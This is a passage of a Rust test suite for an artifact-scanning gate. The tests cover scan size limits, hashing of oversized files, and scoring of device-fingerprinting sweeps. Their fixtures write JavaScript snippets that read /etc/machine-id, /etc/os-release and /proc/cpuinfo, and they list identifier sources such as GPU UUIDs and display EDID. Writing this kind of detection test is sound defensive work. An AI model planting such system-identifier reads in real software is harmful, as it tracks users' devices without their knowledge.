            ScanLimits {
                per_entry_bytes: 1000,
                total_bytes: 150,
                expanded_bytes: 1_000_000,
            },
        )
        .unwrap();
        assert_eq!(v.files_scanned, 3);
        assert!(
            v.findings.iter().any(|f| f.kind == "scan_truncated"),
            "{:?}",
            v.findings
        );
        assert_eq!(v.verdict, "warn", "score {}", v.score);

        // Expanded budget: walk stops early instead of decompressing on.
        let v = gate_with_limits(
            &tar_path,
            None,
            ScanLimits {
                per_entry_bytes: 1000,
                total_bytes: 1000,
                expanded_bytes: 150,
            },
        )
        .unwrap();
        assert!(v.files_scanned < 3, "scanned {}", v.files_scanned);
        assert!(
            v.findings.iter().any(|f| f.kind == "scan_truncated"),
            "{:?}",
            v.findings
        );
        assert_eq!(v.verdict, "warn", "score {}", v.score);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn oversized_single_file_hashes_fully_but_scans_truncated() {
        let base = tmp("bigfile");
        let art = base.join("tool");
        let data = vec![b'x'; 500];
        fs::write(&art, &data).unwrap();
        let v = gate_with_limits(
            &art,
            None,
            ScanLimits {
                per_entry_bytes: 100,
                total_bytes: 100,
                expanded_bytes: 1_000_000,
            },
        )
        .unwrap();
        // Hash covers the whole artifact (streamed), scan does not.
        assert_eq!(v.sha256, sha256_bytes(&data));
        assert!(
            v.findings.iter().any(|f| f.kind == "scan_truncated"),
            "{:?}",
            v.findings
        );
        assert_eq!(v.verdict, "warn", "score {}", v.score);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn directory_total_limit_truncates_with_finding() {
        let base = tmp("dirlimits");
        fs::write(base.join("a.txt"), vec![b'a'; 100]).unwrap();
        fs::write(base.join("b.txt"), vec![b'b'; 100]).unwrap();
        let v = gate_with_limits(
            &base,
            None,
            ScanLimits {
                per_entry_bytes: 1000,
                total_bytes: 120,
                expanded_bytes: 1_000_000,
            },
        )
        .unwrap();
        assert_eq!(v.files_scanned, 2);
        assert!(
            v.findings.iter().any(|f| f.kind == "scan_truncated"),
            "{:?}",
            v.findings
        );
        assert_eq!(v.verdict, "warn", "score {}", v.score);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn fingerprint_fixture_sweep_is_twelve() {
        // Shared synthetic bundle (also scanned by test.sh via the
        // Crush scanner): exactly 12 distinct sources.
        let dir = Path::new(concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../fixtures/fingerprint_bundle"
        ));
        let v = gate(dir, None).unwrap();
        assert_eq!(v.fingerprint_sweep_count, 12, "{:?}", v.fingerprint_sources);
        assert_eq!(v.fingerprint_sources.len(), 12);
        assert!(v.fingerprint_sources.iter().any(|s| s == "gpu_uuid"));
        assert!(v.fingerprint_sources.iter().any(|s| s == "display_edid"));
        let sweep = v
            .findings
            .iter()
            .find(|f| f.kind == "fingerprint_sweep")
            .expect("sweep finding");
        // Weighted like classify: weight 200 -> capped 40 points.
        assert_eq!(v.fingerprint_sweep_weight, 200);
        assert_eq!(sweep.points, 40);
        assert_eq!(sweep.severity, "high");
        assert_eq!(v.verdict, "block", "score {}", v.score);
    }

    #[test]
    fn single_category_source_is_not_a_sweep() {
        // One low-weight category read (distro) is usually innocent:
        // no sweep finding, no warn on its own.
        let base = tmp("osrelease");
        fs::write(
            base.join("app.js"),
            "const os = require('fs').readFileSync('/etc/os-release', 'utf8');\n",
        )
        .unwrap();
        let v = gate(&base, None).unwrap();
        assert_eq!(v.fingerprint_sweep_count, 1);
        assert_eq!(v.fingerprint_sources, vec!["os_release".to_string()]);
        assert!(!v.findings.iter().any(|f| f.kind == "fingerprint_sweep"));
        assert_eq!(v.verdict, "allow", "score {}", v.score);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn category_only_sweep_stays_allow() {
        // Distro + locale + CPU model: three category fields. The
        // weighted sweep bonus is near zero and per-source points
        // are 5 each, so the gate allows — five stable IDs would
        // not. Classify scores the same sweep the same way.
        let base = tmp("category");
        fs::write(
            base.join("app.js"),
            "read('/etc/os-release'); Intl.DateTimeFormat().resolvedOptions(); read('/proc/cpuinfo');\n",
        )
        .unwrap();
        let v = gate(&base, None).unwrap();
        assert_eq!(v.fingerprint_sweep_count, 3, "{:?}", v.fingerprint_sources);
        assert_eq!(v.fingerprint_sweep_weight, 15);
        let sweep = v
            .findings
            .iter()
            .find(|f| f.kind == "fingerprint_sweep")
            .expect("sweep finding");
        assert_eq!(sweep.severity, "low");
        assert!(sweep.points <= 3, "points {}", sweep.points);
        assert_eq!(v.verdict, "allow", "score {}", v.score);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn same_source_in_many_files_counts_once() {
        let base = tmp("repeat");
        for name in ["a.js", "b.js", "c.js"] {
            fs::write(base.join(name), "read('/etc/machine-id');\n").unwrap();
        }
        let v = gate(&base, None).unwrap();
        assert_eq!(v.fingerprint_sweep_count, 1, "{:?}", v.fingerprint_sources);
        assert!(!v.findings.iter().any(|f| f.kind == "fingerprint_sweep"));
        let _ = fs::remove_dir_all(&base);
    }
}
